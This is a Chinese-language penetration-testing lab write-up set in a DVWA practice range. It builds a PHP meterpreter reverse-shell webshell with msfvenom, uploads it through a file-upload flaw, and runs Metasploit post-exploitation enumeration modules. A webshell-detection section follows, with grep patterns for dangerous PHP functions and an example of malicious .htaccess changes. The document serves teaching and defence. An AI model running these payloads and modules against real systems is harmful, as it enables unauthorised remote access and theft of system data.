# 第四章：渗透测试靶场实战

## Metasploit更新及使用
* Metasploit 在 Kali 中默认安装。
    * 更新 metasploit
    `sudo apt update; sudo apt install metasploit-framework`
    ![alt text](pics/0.png)
* 打开Metasploit
    `msfconsole`
    ![alt text](pics/1.png)

## 实验一:使用 Metasploit 创建并利用 DVWA 的文件上传漏洞，并完成 Webshell 的连接

### 步骤一
* 使用 msfvenom 创建一个 PHP meterpreter 反向 TCP shell
`msfvenom -p php/meterpreter/reverse_tcp lhost=172.17.0.1 lport=4444 -f raw > webshell.php`<br>
![alt text](pics/2.png)

### 步骤二
* 在 msfconsole 中配置监听端口
    1. 在 msfconsole 中进⾏配置
    `msfconsole`
    ![alt text](pics/3.png)
    2.  以下命令在 msfconsole 的交互式终端中执⾏,例如以下命令为：use exploit/multi/handler
    `msf6 exploit(multi/handler) > use exploit/multi/handler`
    ![alt text](pics/4.png)
    `msf6 exploit(multi/handler) > set payload php/meterpreter/reverse_tcp`
    ![alt text](pics/5.png)
    `msf6 exploit(multi/handler) > show options`
    ![alt text](pics/6.png)
    `msf6 exploit(multi/handler) > set lhost 172.17.0.1`
    `msf6 exploit(multi/handler) > set lport 4444`
    `msf6 exploit(multi/handler) > exploit` <br>
    ![alt text](pics/7.png)

### 步骤三
* 利用 DVWA 中 low 难度的文件上传漏洞，成功上传webshenll.php文件，完成利用
![alt text](pics/8.png)

### 步骤四
* 利用结果：Webshell 执行后，将在 Meterpreter 中打开一个会话，我们现在可以在终端中执行所有命令
![alt text](pics/9.png)
* 将已连接成功的会话挂在后台
`meterpreter > bg`
![alt text](pics/10.png)

## 实验二：使用 Metasploit 后渗透模块

### 步骤一：使用 checkvm 模块
* checkvm 模块尝试确定系统是否在虚拟环境中运行，如果是，则判断在哪个环境中运行。此模块支持检测 Hyper-V、VMWare、VirtualBox、Xen 和 QEMU/KVM。<br>
![alt text](pics/11.png)<br>
![alt text](pics/12.png)

### 步骤二：使用 enum_configs 模块
* enum_configs 模块收集在常用安装的应用程序和服务（如Apache、MySQL、Samba、Sendmail等）上找到的配置文件。如果在其默认路径中找到配置文件，则模块将假定这是我们想要的文件。<br>
![alt text](pics/13.png)<br>
![alt text](pics/14.png)

### 步骤三：使用 enum_network 模块
* enum_network模块从目标系统IPTables规则、接口、无线信息、开放和监听端口、活动网络连接、DNS信息和SSH信息收集网络信息。
![alt text](pics/15.png)
![alt text](pics/16.png)

### 步骤四：使用 enum_system 模块
* enum_system 模块收集系统信息。它收集已安装的软件包、已安装的服务、挂载信息、用户列表、用户 bash 历史记录和 cron 作业
![alt text](pics/17.png)
![alt text](pics/18.png)

## 实验三：Webshell 检测实践

### 步骤一：检查服务器访问日志和错误日志
* 首先，必须过滤服务器访问日志和错误日志，以查找 Web Shell 正在使用的常见关键字。这包括文件名和/或参数名称。
    * 例如：下面的示例允许在 Apache HTTP Server 的访问日志中的 URL 中搜索字符串。
    `cat /var/log/apache2/access.log | awk -F\" ' { print $1,$2 } ' | grep "shell"`

### 步骤二：检查 Web 服务器根目录
```
cd /var/www/html/
grep -RPn "(passthru|exec|eval|shell_exec|assert|str_rot13|system|phpinfo|base64_decode|chmod|mkdir|fopen | *\("
```

### 步骤三：检查最近几天内容修改的文件
* 搜索最近 X 天内修改的文件。在以下示例中，我们搜索了最后一天内更改*.php 的文件，但建议搜索任意文件更改，因为 Web shell 也可以嵌入到图像或任何其他文件中。
`find -name '*.php' -mtime -1 -ls`

### 步骤四：检查异常网络流量和网络连接
* `ss -t -u -a`

### 步骤五：检查敏感配置文件
* 分析 .htaccess 文件以进行修改。以下是攻击者可能对 .htaccess 文件进行的更改
示例
```
# The AddType directive maps the given filename extensions onto the specified content type
AddType application/x-httpd-php .htaccess
AddType application/x-httpd-php .jpg
```

![alt text](pics/19.png)



